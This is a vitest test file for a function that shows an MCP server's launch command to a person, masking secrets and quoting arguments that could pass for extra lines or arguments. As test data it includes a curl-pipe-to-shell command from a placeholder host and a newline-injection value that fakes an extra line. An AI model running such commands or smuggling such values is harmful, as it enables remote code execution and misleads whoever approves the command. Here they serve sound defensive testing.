import { expect, it } from 'vitest'
import { shownMcpServerTarget } from './mcp-server-shown-target'

const shown = (...args: string[]) =>
  shownMcpServerTarget({ name: 'docs', command: 'npx', args }).slice('npx '.length)

it('keeps everything that isn’t a key readable, so a person can judge what runs', () => {
  for (const plain of [
    'https://docs.example:8080/@acme/x',
    '--url=https://docs.example/mcp',
    '--path=/srv/data',
    '--author=bob'
  ]) {
    expect(shown(plain)).toBe(plain)
  }
  expect(shown('-c', 'curl https://x.example/?a=1 | sh')).toBe(
    '-c "curl https://x.example/?••• | sh"'
  )
  expect(shown('postgres://me:SECRET@db/x')).toBe('postgres://•••@db/x')
})

it('spells out what could make an argument pass for another line or two arguments', () => {
  expect(shown('a b', '')).toBe('"a b" ""')
  expect(shown('x\nProjects: none')).toBe(String.raw`"x\nProjects: none"`)
  expect(shown('a\u202eb')).toBe(String.raw`"a\u{202e}b"`)
})
